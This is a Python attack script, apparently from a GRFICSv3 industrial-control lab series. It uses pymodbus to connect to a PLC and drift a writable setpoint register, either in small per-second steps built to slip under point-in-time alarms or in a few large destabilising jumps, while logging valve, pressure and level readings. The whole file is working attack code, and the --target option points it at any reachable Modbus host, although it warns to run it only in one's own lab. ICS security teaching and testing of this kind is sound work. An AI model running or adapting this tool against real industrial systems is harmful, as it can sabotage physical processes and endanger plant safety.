#!/usr/bin/env python3
"""
stuxnet_drift.py - Stuxnet-style incremental parameter drift (GRFICSv3).

Real-world Stuxnet (Natanz, ~2010):
  Cycled the FREQUENCY of centrifuge VFDs (≈1064 Hz nominal → 1410 Hz,
  later → 2 Hz) in infrequent bursts, while REPLAYING ~21s of recorded
  "normal" sensor data to operators so the HMI looked healthy. Its stealth
  came from sensor spoofing + infrequent large excursions — NOT from small
  values. This script does not replay/spoof anything (out of scope here).
  It demonstrates the OTHER half of the idea: a gradual
  ramp whose individual steps are too small to trip point-in-time alarms,
  so only trend analysis catches it.

This is a real DRIFT, not a single write:
  - --subtle:     many tiny steps over the whole window. Each write is a
                  fraction of a percent. The cumulative trend is the weapon.
  - --aggressive: a few large steps up front, then hold. Immediately
                  visible/destabilizing — the contrast case.

Target HR 1025 (a_setpoint, %MW1) — confirmed externally writable in
Part 13d. Unlike %QW, %MW writes stick, so each increment accumulates.

WARNING: Writes to a live PLC. Run only in your own lab.

Usage:
    python3 stuxnet_drift.py --subtle
    python3 stuxnet_drift.py --aggressive
    python3 stuxnet_drift.py --register 1026 --subtle --duration 120
"""
import argparse
import sys
import time

from pymodbus.client import ModbusTcpClient

PLC_IP = "192.168.95.2"
PORT = 502
FULL_SCALE = 65535
DEFAULT_REG = 1025      # a_setpoint, %MW1 — confirmed writable in Part 13d

MONITOR_REGS = {
    106: ("valve_pos", 100, "%"),
    108: ("pressure", 3200, "kPa"),
    109: ("level", 100, "%"),
}


def eng(raw: int, scale: float) -> float:
    return (raw / FULL_SCALE) * scale


def monitor_str(client):
    parts = []
    for addr, (name, scale, _unit) in MONITOR_REGS.items():
        ir = client.read_input_registers(address=addr, count=1, slave=1)
        if not ir.isError():
            parts.append(f"{name}={eng(ir.registers[0], scale):.1f}")
    return "  ".join(parts)


def main():
    ap = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", default=PLC_IP, help="PLC IP")
    ap.add_argument("--register", type=int, default=DEFAULT_REG,
                    help="Holding register to drift (default: 1025)")
    mode = ap.add_mutually_exclusive_group(required=True)
    mode.add_argument("--subtle", action="store_true",
                      help="Many tiny steps over the window (trend-evading)")
    mode.add_argument("--aggressive", action="store_true",
                      help="A few large steps up front (immediately visible)")
    ap.add_argument("--duration", type=int, default=60,
                    help="Total ramp/observation window, seconds (default: 60)")
    args = ap.parse_args()

    client = ModbusTcpClient(args.target, port=PORT, timeout=2)
    if not client.connect():
        print(f"[!] Cannot connect to {args.target}:{PORT}")
        return 1

    rr = client.read_holding_registers(address=args.register, count=1,
                                        slave=1)
    if rr.isError():
        print(f"[!] Cannot read HR {args.register}: {rr}")
        return 1
    original = rr.registers[0]

    if args.subtle:
        label = "SUBTLE drift (+10% over the full window)"
        final = min(int(original * 1.10), FULL_SCALE)
        n_steps = args.duration                       # one tiny step / sec
    else:
        label = "AGGRESSIVE drift (->5x in the first few steps)"
        final = min(original * 5, FULL_SCALE)
        n_steps = min(5, args.duration)               # a few big steps

    total_delta = final - original
    step_delta = total_delta / n_steps if n_steps else 0

    print(f"[+] Mode: {label}")
    print(f"[+] HR {args.register}: {original} -> {final} "
          f"({total_delta:+d} raw over {n_steps} steps, "
          f"~{step_delta:+.1f}/step)\n")

    print(f"[+] BASELINE: {monitor_str(client)}\n")

    print(f"[!] DRIFT START at {time.strftime('%H:%M:%S')} — "
          f"ramping for {args.duration}s\n")

    for i in range(args.duration):
        # Ramp only during the first n_steps; then hold at `final`.
        if i < n_steps:
            value = int(round(original + step_delta * (i + 1)))
        else:
            value = final
        value = max(0, min(value, FULL_SCALE))
        client.write_register(address=args.register, value=value, slave=1)

        # Read the register back — %MW sticks, so the drift accumulates.
        rb = client.read_holding_registers(address=args.register, count=1,
                                            slave=1)
        hr_now = rb.registers[0] if not rb.isError() else -1

        time.sleep(1)
        print(f"    T+{i+1:3d}s  HR{args.register}={hr_now:<6d}  "
              f"{monitor_str(client)}")

    client.write_register(address=args.register, value=original, slave=1)
    print(f"\n[+] RESTORED at {time.strftime('%H:%M:%S')}: "
          f"HR {args.register} = {original}")
    client.close()

    print("\n[+] Same FC6 packets throughout — only the value field changes.")
    print("    Subtle: each step is below a point-in-time alarm; the TREND "
          "is the attack.")
    print("    Real Stuxnet also SPOOFED the sensor feed (out of scope "
          "here).")
    return 0


if __name__ == "__main__":
    sys.exit(main())
